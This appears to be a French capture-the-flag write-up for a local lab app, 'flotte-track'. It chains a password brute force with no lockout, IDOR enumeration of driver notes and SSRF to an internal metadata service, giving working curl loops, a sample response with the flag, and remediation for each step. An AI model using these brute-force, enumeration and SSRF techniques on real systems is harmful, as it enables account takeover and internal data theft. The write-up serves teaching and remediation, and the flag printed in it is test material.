# Writeup — flotte-track (challenge3)

Difficulté : Facile • Topics : Enumeration & Brute Force → IDOR → SSRF
URL : http://localhost:8003 • Flag : `UNIALONE{ssrf_fl0tte_idor_c4e8}`

## Vue d'ensemble

Chaîne : **brute force du compte de service `svc-monitor`** (aucun verrouillage)
→ **IDOR sur les notes de bord** (le rôle est vérifié, pas le périmètre) →
**SSRF via l'outil d'intégration** vers la passerelle metadata interne → flag.

---

## Étape 1 — Enumeration & Brute Force : mot de passe faible sans verrouillage

Connexion de test :

```bash
curl -s -c jar -X POST http://localhost:8003/login -d "u=dispatcher&p=Dispatcher2026" -o /dev/null
```

Le message d'erreur est générique mais **aucun verrouillage, aucune
temporisation** : chaque tentative est traitée immédiatement. Le README signale
le compte `svc-monitor` et fournit la wordlist `/static/wordlist.txt`.

Brute force (curl, ou hydra) :

```bash
while read -r w; do
  code=$(curl -s -o /dev/null -w "%{http_code}" \
    -d "u=svc-monitor&p=$w" http://localhost:8003/login)
  [ "$code" = "302" ] && { echo "[+] MOT DE PASSE: $w"; break; }
done < <(curl -s http://localhost:8003/static/wordlist.txt)
```

Mot de passe retrouvé : **`track123`** (présent dans la wordlist).

**Pourquoi ça marche** : mot de passe faible + absence totale de rate limiting.
**Remédiation** : verrouillage progressif / CAPTCHA après N échecs,
authentification MFA sur les comptes de service, secrets longs générés.

## Étape 2 — IDOR : notes de bord au-delà du périmètre

Connecté en `svc-monitor` (rôle `monitor`) :

```bash
curl -s -c jar2 -X POST http://localhost:8003/login -d "u=svc-monitor&p=track123" -o /dev/null
curl -s -b jar2 http://localhost:8003/record/7
```

La fiche privée #7 (audit 2026) est visible pour le rôle `monitor` et évoque la
passerelle metadata. Le contrôleur `/api/driver/<id>/notes` vérifie **le rôle**,
mais **jamais le rattachement** du chauffeur au compte demandeur :

```python
if session['role'] != 'monitor':
    return '{"error": ...}', 403
# ... aucune vérification d'appartenance : lecture de TOUS les chauffeurs
```

Le compte de suivi n'a pourtant **aucun chauffeur rattaché**. On énumère les
identifiants de chauffeurs (1..48) :

```bash
for i in $(seq 1 48); do
  curl -s -b jar2 "http://localhost:8003/api/driver/$i/notes" \
    | grep -q metadata && echo "[+] chauffeur $i -> metadata !"
done
# [+] chauffeur 42 -> metadata !
```

```json
{"driver_id": 42, "notes": [{"note": "Passerelle metadata interne :
http://metadata:5000/health — la cle flotte y est exposee...", ...}]}
```

**Pourquoi ça marche** : contrôle de rôle (vertical) présent, contrôle de
périmètre (horizontal) absent → IDOR. **Remédiation** : vérifier
`note.driver ∈ monitored_drivers(current_user)` à chaque requête, ACL en base.

## Étape 3 — SSRF : lecture de la passerelle interne

L'outil « integration » (`/tools/import`) interroge n'importe quelle URL **sans
restriction de cible** — y compris les hôtes du réseau interne Docker,
inaccessibles depuis l'extérieur :

```bash
curl -s -b jar2 -X POST http://localhost:8003/tools/import \
  --data-urlencode "url=http://metadata:5000/health"
```

```json
{"service": "fleet-metadata", "status": "ok",
 "secret": "UNIALONE{ssrf_fl0tte_idor_c4e8}", ...}
```

**Pourquoi ça marche** : la cible est entièrement contrôlée par l'utilisateur et
l'application vit sur le réseau interne. **Remédiation** : allow-list stricte de
domaines/schémas, blocage des IP privées (résolution DNS → validation), segment
réseau + identité mutuelle entre services.

## Flag

```
UNIALONE{ssrf_fl0tte_idor_c4e8}
```

Emplacement : réponse de `http://metadata:5000/health` (conteneur `metadata`,
réseau interne), également dans `flag.txt` à la racine du challenge.

## Récapitulatif remédiation

| Vuln | Cause racine | Fix |
|---|---|---|
| Brute force | pas de verrouillage | rate limiting, MFA service accounts |
| IDOR | pas de contrôle de périmètre | ACL par propriétaire/portée |
| SSRF | cible non restreinte | allow-list, blocage IP privées |
